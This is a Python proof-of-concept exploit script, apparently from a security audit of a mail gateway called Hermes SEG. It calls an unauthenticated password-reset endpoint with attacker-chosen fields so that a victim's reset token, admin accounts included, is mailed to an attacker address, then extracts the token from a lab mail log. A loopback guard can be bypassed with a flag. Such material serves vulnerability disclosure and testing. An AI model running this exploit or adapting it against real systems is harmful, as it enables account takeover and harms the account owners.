#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
F-002 — Unauthenticated password-reset token minting
====================================================

Hermes SEG 261102, CWE-306. LAB ONLY.

`user-auth/inc/process_password_reset_request.cfm` is directly reachable under
the public `/user-auth/` prefix. It trusts `userEmail`, `ldapUsername`,
`userType`, `notificationMethod` and `tokenRecipient` from the request, inserts a
pending reset row and mails the reset link to the attacker-chosen address. The
captcha, LDAP existence check and admin lockout live only in the caller
(`forgot_password.cfm`) and are bypassed.

This script mints the token and reads it back from the lab SMTP sink, proving
delivery to the attacker-controlled mailbox.

Usage:
  python3 f002_reset_token_mint.py --email alice@lab.local --recipient attacker@lab.local
  python3 f002_reset_token_mint.py --token-out /tmp/token.txt
"""

import argparse
import os
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

LOOPBACK = {"127.0.0.1", "localhost", "::1"}
DEFAULT_BASE = "http://127.0.0.1:8888"
DEFAULT_MAILDROP = "/tmp/opencode/hermes-lab/runtime/maildrop.log"


def guard(base, force):
    host = urllib.parse.urlparse(base).hostname
    if host not in LOOPBACK and not force:
        sys.exit("refusing non-loopback target %r (use --force-lab for an isolated lab)" % host)
    return base.rstrip("/")


def http_get(url, timeout=30):
    class NoRedirect(urllib.request.HTTPRedirectHandler):
        def redirect_request(self, *a, **kw):
            return None

    req = urllib.request.Request(url, headers={"User-Agent": "hermes-lab-poc-f002/1.0"})
    opener = urllib.request.build_opener(NoRedirect)
    try:
        with opener.open(req, timeout=timeout) as r:
            return r.status, r.read().decode("utf-8", "replace"), dict(r.headers)
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace"), dict(e.headers)
    except Exception as e:
        return 0, "ERROR: %s" % e, {}


def read_maildrop(path):
    try:
        with open(path, "rb") as fh:
            return fh.read().decode("utf-8", "replace")
    except OSError:
        return ""


def main():
    p = argparse.ArgumentParser(description="F-002 lab PoC (isolated lab only)")
    p.add_argument("--base", default=DEFAULT_BASE)
    p.add_argument("--email", default="alice@lab.local", help="victim account")
    p.add_argument("--ldap-username", default="alice@lab.local", help="LDAP cn written into the row")
    p.add_argument("--user-type", default="mailbox", choices=["mailbox", "relay", "admin"])
    p.add_argument("--recipient", default="attacker@lab.local", help="tokenRecipient")
    p.add_argument("--maildrop", default=DEFAULT_MAILDROP, help="lab SMTP sink log")
    p.add_argument("--token-out", default="", help="write the token to this file")
    p.add_argument("--wait", type=int, default=25)
    p.add_argument("--timeout", type=int, default=40)
    p.add_argument("--force-lab", action="store_true")
    args = p.parse_args()
    base = guard(args.base, args.force_lab)

    try:
        offset = os.path.getsize(args.maildrop)
    except OSError:
        offset = 0

    query = urllib.parse.urlencode(
        {
            "userEmail": args.email,
            "ldapUsername": args.ldap_username,
            "userType": args.user_type,
            "notificationMethod": "email",
            "tokenRecipient": args.recipient,
        }
    )
    url = "%s/user-auth/inc/process_password_reset_request.cfm?%s" % (base, query)
    print("[*] GET %s" % url)
    status, body, headers = http_get(url, args.timeout)
    print("[*] HTTP %s (Location: %s)" % (status, headers.get("Location", "-")))

    token = None
    deadline = time.time() + args.wait
    while time.time() < deadline and not token:
        match = re.findall(r"token=([A-Za-z0-9]{64})", read_maildrop(args.maildrop)[offset:])
        if match:
            token = match[-1]
            break
        time.sleep(1)

    if not token:
        print("[-] FAIL: no token found in the lab maildrop")
        print("    a pending request for the same address within 15 minutes returns reason=8;")
        print("    clear password_reset_requests for the address or use another --email")
        return 1

    print("[+] token: %s" % token)
    if args.token_out:
        with open(args.token_out, "w") as fh:
            fh.write(token + "\n")
        print("[+] token written to %s" % args.token_out)
    print("[+] PASS: a pending reset token for %r was delivered to %r" % (args.email, args.recipient))
    return 0


if __name__ == "__main__":
    sys.exit(main())
